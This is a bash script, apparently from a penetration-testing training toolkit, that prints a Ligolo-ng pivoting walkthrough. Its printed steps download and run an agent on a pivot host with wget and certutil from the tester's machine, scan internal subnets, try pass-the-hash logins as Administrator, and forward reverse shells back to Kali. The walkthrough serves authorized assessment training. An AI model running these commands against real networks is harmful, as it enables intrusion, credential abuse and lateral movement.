#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Ligolo-ng Modern TUN Pivoting Helper
#
# Usage:
#   ./ligolo_helper.sh [KALI_IP] [INTERNAL_SUBNET] [PORT]
#
# Examples:
#   ./ligolo_helper.sh 192.168.45.178 172.16.20.0/24
#   ./ligolo_helper.sh 10.10.14.5 10.10.10.0/24 11601
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

# A fixed field index (e.g. $7) breaks on a VPN/tunnel default route
# with no gateway hop - e.g. HTB's OpenVPN tun0, whose `ip route get 1`
# output is "1.0.0.0 dev tun0 src 10.10.14.5 uid 1000" instead of
# "... via <gw> dev eth0 src <ip> uid 1000". Fixed-field extraction
# would silently grab the trailing uid value instead of the real IP.
# Searching for the field *after* the literal "src" token works for
# both route shapes.
KALI_IP="${1:-$(ip route get 1 2>/dev/null | awk '{for(i=1;i<=NF;i++) if ($i=="src") {print $(i+1); exit}}')}"
[[ -z "$KALI_IP" ]] && KALI_IP="KALI_IP"
INTERNAL_SUBNET="${2:-172.16.20.0/24}"
PORT="${3:-11601}"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║          LIGOLO-NG MODERN TUN PIVOTING WIZARD           ║"
echo "║    True Layer-3 Tunneling | Raw Nmap & Masscan Routing   ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Kali IP        : $KALI_IP"
echo "Internal Subnet: $INTERNAL_SUBNET"
echo "Proxy Port     : $PORT"
echo

# ─────────────────────────────────────────────
# 1. Step-by-Step Ligolo-ng Setup
# ─────────────────────────────────────────────
label "STEP 1: INITIALIZE TUN INTERFACE ON KALI (Run Once as Root)"

cat << TUNEOF
  # Create the persistent TUN interface:
  sudo ip tuntap add user $(whoami) mode tun ligolo
  sudo ip link set ligolo up

  # Add IP routing for the target internal subnet:
  sudo ip route add $INTERNAL_SUBNET dev ligolo

  # Verify route exists:
  ip route show | grep ligolo
TUNEOF
echo

label "STEP 2: START LIGOLO PROXY SERVER (On Kali)"

echo "  # Run proxy with self-signed certificate:"
echo "  ligolo-proxy -selfcert -laddr 0.0.0.0:$PORT"
echo
info "Inside the ligolo-proxy console when an agent connects:"
echo "  ligolo-ng » session            # list active sessions"
echo "  ligolo-ng » session (select 1) # choose session"
echo "  ligolo-ng » start              # starts routing through the TUN device!"
echo

label "STEP 3: EXECUTE LIGOLO AGENT (On Pivot Host)"

echo -e "${GREEN}[On Linux Pivot Target]:${NC}"
echo "  wget http://$KALI_IP:8080/agent_linux -O /tmp/agent"
echo "  chmod +x /tmp/agent"
echo "  /tmp/agent -connect $KALI_IP:$PORT -ignore-cert &"
echo
echo -e "${GREEN}[On Windows Pivot Target]:${NC}"
echo "  certutil -urlcache -split -f http://$KALI_IP:8080/agent.exe C:\\Temp\\agent.exe"
echo "  C:\\Temp\\agent.exe -connect $KALI_IP:$PORT -ignore-cert"
echo

label "STEP 4: DIRECT INTERNAL SUBNET SCANNING (No Proxychains Needed!)"

echo -e "${GREEN}Scan internal subnet directly with full Nmap capabilities:${NC}"
echo "  nmap -sS -Pn -p 22,80,443,445,3389 $INTERNAL_SUBNET"
echo "  masscan -p1-10000 $INTERNAL_SUBNET --rate=1000"
echo "  cme smb $INTERNAL_SUBNET -u Administrator -H <HASH>"
echo

label "STEP 5: REVERSE ACCESS (Listen on Kali from Internal Target)"

echo "  # In ligolo-proxy console to forward internal traffic back to Kali:"
echo "  ligolo-ng » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp"
echo "  # Now internal targets can send reverse shells to Pivot_Host_IP:4444!"
echo

# ─────────────────────────────────────────────
# 2. Cleanup Commands
# ─────────────────────────────────────────────
label "STEP 6: CLEANUP WHEN DONE"
echo "  sudo ip route del $INTERNAL_SUBNET dev ligolo"
echo "  sudo ip link set ligolo down"
echo "  sudo ip tuntap del mode tun ligolo"
echo

ok "Ligolo-ng wizard generation complete."
